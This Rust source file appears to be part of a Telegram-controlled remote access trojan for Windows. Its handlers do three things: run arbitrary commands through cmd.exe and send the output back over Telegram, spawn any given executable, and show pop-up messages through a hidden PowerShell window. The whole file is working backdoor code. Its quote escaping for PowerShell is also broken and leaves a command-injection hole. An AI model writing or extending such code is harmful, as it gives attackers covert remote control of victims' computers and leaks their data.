use std::process::Command;
use reqwest::blocking::Client;
use crate::telegram::{send_message, escape_html};   // BUGFIX #2

pub fn cmd(client: &Client, args: &str) {
    if args.is_empty() {
        return send_message(client, "<b>Error</b>\n<pre>Usage: #c &lt;cmd&gt;</pre>");
    }
    let out = Command::new("cmd.exe").args(&["/C", args]).output();
    match out {
        Ok(o) => {
            let stdout = String::from_utf8_lossy(&o.stdout);
            let stderr = String::from_utf8_lossy(&o.stderr);
            let msg = format!(
                "<b>Command</b>\n<pre>{}</pre>\n<b>Output</b>\n<pre>{}</pre>\n<b>Errors</b>\n<pre>{}</pre>",
                escape_html(args), escape_html(&stdout), escape_html(&stderr)
            );
            send_message(client, &msg);
        }
        Err(e) => {
            send_message(client, &format!("<b>Error</b>\n<pre>{}</pre>", escape_html(&e.to_string())));
        }
    }
}

pub fn exec(client: &Client, args: &str) {
    if args.is_empty() {
        return send_message(client, "<b>Error</b>\n<pre>Usage: #e &lt;path&gt;</pre>");
    }
    let _ = Command::new(args).spawn();
    send_message(client, &format!("<b>Executed</b>\n<pre>{}</pre>", escape_html(args)));
}

pub fn msg(client: &Client, args: &str) {
    if args.is_empty() {
        return send_message(client, "<b>Error</b>\n<pre>Usage: #m &lt;text&gt;</pre>");
    }
    // escape single quotes for PS
    let safe = args.replace('\'', "\\'");
    let ps = format!(
        "Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.MessageBox]::Show('{}','Alert')",
        safe
    );
    let _ = Command::new("cmd.exe")
        .args(&["/C", "powershell", "-WindowStyle", "Hidden", "-Command", &ps])
        .spawn();
    send_message(client, "<b>Status</b>\n<pre>message sent to screen</pre>");
}